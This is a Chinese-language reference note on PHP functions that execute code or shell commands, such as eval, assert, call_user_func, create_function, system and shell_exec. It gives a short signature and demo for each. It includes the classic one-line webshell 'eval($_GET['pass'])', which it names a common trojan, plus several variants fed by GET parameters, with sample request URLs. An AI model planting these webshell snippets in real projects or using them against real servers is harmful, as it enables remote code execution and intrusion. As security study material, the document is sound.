# php危险函数

# 1.eval()

```
mixed eval ( string $code )
```

把字符串code作为php代码执行。常见的一句话木马：

```
<?php
eval($_GET['pass']);
?>
```

```
http://xxx/codeexec.php?pass=phpinfo();
```

# 2.assert()

assert() 会检查指定的 assertion 并在结果为 FALSE 时采取适当的响 应。如果 assertion 是字符串，

它将会被 assert() 当做 PHP 代码来 执行。

```
bool assert ( mixed $assertion [, string $description ] )
```

```
bool assert ( mixed $assertion [, Throwable $exception ] )
```

```
<?php
assert($_GET['pass']);
?>
```

访问同eval

# 3.preg_replace

```
mixed preg_replace ( mixed $pattern , mixed
$replacement , mixed $subject [, int $limit = -1
[, int &$count ]] )
```

查找subject字段中的pattern字段，若有，用replacement字段替换。当使用被弃用的 e 修饰符时, 这个函数会转义一些字符，在完成替换后，引擎会将结果字符串作为php代码使用eval方式进行评估并将返回值作为最终参与替换的字符串

# 4.call_user_func() ?

调用其他函数的函数，callback按需使用system等

```
mixed call_user_func ( callable $callback [, mixed
$parameter [, mixed $... ]] )
```

第一个参数 callback 是被调用的回调函数，其余参数是回调函数的参数。 传入call_user_func()的参数不能为引用传递。

```
<?php
call_user_func($_GET['chybeta'],$_GET['ph0en1x']);
?>
```

  

```
Http://localhost/codeexec.php?chybeta=assert&ph0en1x=phpinfo()
```

  

# 5.call_user_func_array()

```
mixed call_user_func_array ( callable $callback , array $param_arr )
```

```
<?php
call_user_func_array($_GET['chybeta'],$_GET['ph0en1x']);
?>
```

```
http://localhost/codeexec.php?chybeta=assert&ph0en1x[]=phpinfo()
```

  

# 6.create_function

```
string create_function ( string $args , string $code )
```

该函数的内部实现用到了eval，所以也具有相同的安全问题。第一 个参数args是后面定义函数的参数，第二个参数是函数的代码。

```
<?php
$a = $_GET['chybeta'];
$b = create_function('$a',"echo $a");
$b('');
?>
```

```
http://localhost/codeexec.php?chybeta=phpinfo();
```

  

# 7.array_map()

```
array_map ( callable $callback , array $array1 [, array $... ] )
```

作用是为数组的每个元素应用回调函数 。其返回值为数组，是为 array1 每个元素应用 callback函数之后的数组。 callback 函数形参 的数量和传给 array_map() 数组数量，两者必须一样。

```
<?php
$array = array(0,1,2,3,4,5);
array_map($_GET['chybeta'],$array);
?>
```

```
http://localhost/codeexec.php?chybeta=phpinfo
```

注意没有括号和分号

---

# 系统命令执行相关

## 1.system()

```
string 1 system ( string $command [, int &$return_var ] )
```

command是要执行的命令。return_var，如果提供 return_var 参 数， 则外部命令执行后的返回状态将会被设置到此变量中。

```
<?php
system("whoami");
?>
```

## 2.passthru()

```
void passthru ( string $command [, int &$return_var ] )
```

command是要执行的命令。return_var，如果提供 return_var 参数， Unix 命令的返回状态会被记录到此参数。

```
<?php
passthru("whoami");
?>
```

  

## 3.exec()

```
string exec ( string $command [, array &$output [,int &$return_var ]] )
```

exec() 执行 command 参数所指定的命令。

```
<?php
echo exec("whoami");
?>
```

## 4.pcntl_exec()

```
void 1 pcntl_exec(string $path [, array $args [, array $envs ]] )
```

path是可执行二进制文件路径或一个在文件第一行指定了一个可执行文件路径标头的脚本args是一个要传递给程序的参数的字符串数组。

```
<?php
pcntl_exec("/bin/bash", array("whoami"));
?>
```

## 5.shell_exec()

```
string shell_exec ( string $cmd )
```

cmd是要执行的命令

```
<?php
echo shell_exec("whoami");
?>
```

## 6.popen()

```
resource popen ( string $command , string $mode )
```

打开一个指向进程的管道，该进程由派生给定的 command 命令执行而产生。 后面的mode，当为‘r’，返回的文件指针等于命令的 STDOUT，当为 ‘w’，返回的文件指针等于命令的 STDIN

```
<?php
$handle = popen("/bin/ls", "r");
?>
```

## 7.proc_open()

```
resource proc_open ( string $cmd , array
$descriptorspec , array &$pipes [, string $cwd [,
array $env [, array $other_options ]]] )
```

cmd是要执行的命令

## 8.` (反单引号)

在php中称之为执行运算符，PHP 将尝试将反引号中的内容作为 shell 命令来执行，并将其输出信息返回（即可以赋给一个变量而不是简单地丢弃到标准输出，使用反引号运算符“`”的效果与函数shell_exec() 相同。

```
<?php
echo `whoami`;
?>
```

## 9.ob_start()

```
ob_start(?callable $callback = null, int $chunk_size = 0, int $flags = PHP_OUTPUT_HANDLER_STDFLAGS): bool
```

函数成功时返回 `true`，失败时返回 `false`。

调用了`ob_start()`后，所有输出数据会被先拦截并暂存到这个内部缓冲区里，直到你主动或脚本结束时，才一次性发送给浏览器
